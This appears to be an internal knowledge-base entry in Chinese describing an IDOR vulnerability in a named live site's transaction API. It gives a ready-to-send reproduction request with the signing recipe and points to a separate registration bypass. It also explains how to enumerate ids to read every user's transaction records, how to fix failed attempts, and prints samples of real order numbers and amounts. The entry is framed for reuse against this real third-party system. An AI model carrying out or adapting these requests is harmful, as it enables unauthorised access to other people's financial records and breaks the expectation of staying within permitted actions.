## 漏洞定性
POST /api/Rec/Transaction/TransactionDetail2 以 body {"id":N} 读取交易流水单据，服务端**不校验单据归属**：任意登录态（任意账号的 member token）可按自增 id 枚举读取商户内任意用户的交易流水明细（含他人充值/扣款流水号、金额、时间、对手单号）。同族端点 /api/Rec/Transaction/TransactionDetail（无 2）同 id 同数据、字段更少，同受影响。

## 前置条件
1. 任意一个已注册账号的 member token（Bearer 即可，账号可以是自建的，与数据无关联关系）。注册通道见 kb#524（三闸门绕过，注册即下发 token）。
2. 签名通道（kb#510 sign.py 直接复用）：
   - key = SHA256("comprehensive-next-api-request:" + Authorization 原值)（登录态请求用 token 原值，不是 "guest"）
   - 请求头 X-Request-Sign: 1 / x-ts(毫秒) / x-nonce(uuid) / x-signature(HMAC-SHA256)
   - 签名 path 带 /api 前缀（与 kb#510 的 call() 一致）
3. 请求头必带 Origin/Referer: https://<主站域名>（本例 https://llq6fa.45640399.cc），缺则 400 域名信息异常。
4. API 网关：583-api1.doeuqa.vip（api3/api4/api5 同后端，任选其一）。

## 复现请求
POST /api/Rec/Transaction/TransactionDetail2 HTTP/1.1
Host: 583-api1.doeuqa.vip
Origin: https://llq6fa.45640399.cc
Authorization: Bearer <账号A 的 member token>
X-Request-Sign: 1
x-ts: <毫秒时间戳>
x-nonce: <uuid>
x-signature: <按 kb#510 算法>
Content-Type: application/json

{"id":13}

→ HTTP 200 {"isSuccess":true,"errorCode":10000,"data":{"id":13,"amount":-500,"status":"交易成功","type":"","createTime":"2026-02-08 00:00:34","number":"Q341770480094002","remarks":"Q341770480094001 "}}

## 判据链（三步，缺一不可）
【1 账号分叉判别】三个互不相干的账号（各自 token，MerchantId 10013）请求同一 id ∈ {0,13,500}，回包的 number/amount/type/createTime 逐字段一致 → 响应与调用者身份无关，服务端零归属过滤。
【2 正对照】两账号自身 POST /api/Rec/Transaction/GetPageList {"pageIndex":1,"pageSize":20} 均 → {"data":{"total":0,"hasRecords":false,"dataList":[]}}，自身从未产生任何流水，却仍能读 id=1 起的真实单据 → 排除"读到的是自己单据"的误报。
【3 幂等】同 id 重复读 3 次逐字节一致（如 id=2 号单 number=Q311770478406001, amount=500）。
【证伪条件】若出现任一账号对任一 id 返回与其它账号不同的数据（归属校验存在），或 GetPageList 有自有单据者只能读到自有 id —— 本次 9 组三账号对照全部一致，证伪条件未命中。

## id 空间行为矩阵（实测）
- id=0 回真实单 {"id":0,"amount":8,"number":"Q381789525425003","remarks":"周礼金"}（空 body 等价 id=0，模型缺省值直查）。
- 0..40 命中 33/41 真实流水单（含"余额充值" 200/500、负额单 -200/-500、"人工扣减"/"余额扣减"）；id=1..10/12..22/24..33/35/37/39/40 均命中。
- id=11/16/23/28/34/36/38/50/100/5000/100000 → 200 errorCode=-20001 "数据不存在！"；id=500/1000/10000/1000000 命中真实单 → id 空间稀疏但延展到百万级，可按 id 顺序读全商户流水。
- 字符串容错：{"id":"0"}/{"id":"1"} 同数值 id 命中；{"Id":1} 大写字段同命中；id:null/""/"abc" → 200 -10000 "The JSON value could not be converted to System.Int32"（.NET 反序列化错误原文回显）。
- 匿名（guest 签名、无 Bearer）访问两端点均 401 → 需登录态，但**不限哪个登录态**。
- Withdraw 类专用端点猜测路径均 404。

## 数据面
单条约 17 字段：number（Q3*/82*/88* 三前缀）、amount（含负额）、type（可为空串）、status="交易成功"、createTime/createTimeStamp、remarks（负额单 remarks 引用对手单号，形如提现/扣款对账）、rechargeApplyAmount/feeAmount/arrivalAmount/exchangeRate 等；该视图 agentAccountId/memberAccountId/agentName/memberName 恒 0/None，泄露面为交易流水业务明细而非账号名。负额+对手单号形态的单据最接近提现/扣款对账单视图（可作为提现单的间接可见形态）。

## 失败常见原因
- 401 "Missing API request signature"：签名头缺失/算错（检查 key 是否用了 Authorization 原值而不是 "guest"）。
- 401（无 Bearer）：匿名不放行，IDOR 需要任意登录态。
- 400 "域名信息异常，操作不合法"：缺 Origin/Referer 头。
- errorCode -20001 "数据不存在！"：id 未命中，属稀疏分布，换段/加大 id 继续。
- errorCode -10000 "The JSON value could not be converted to System.Int32"：body 类型错，id 需为 Int32（字符串数字也接受）。

## 约束与未证部分（复用时同样遵守）
- 全程只读、最小样本（id 0..90 + 6 个大数散点），未导出、未批量枚举、未碰写接口。
- 未证实负额单一定属于"提现"类型（type 为空串，仅形态判断）。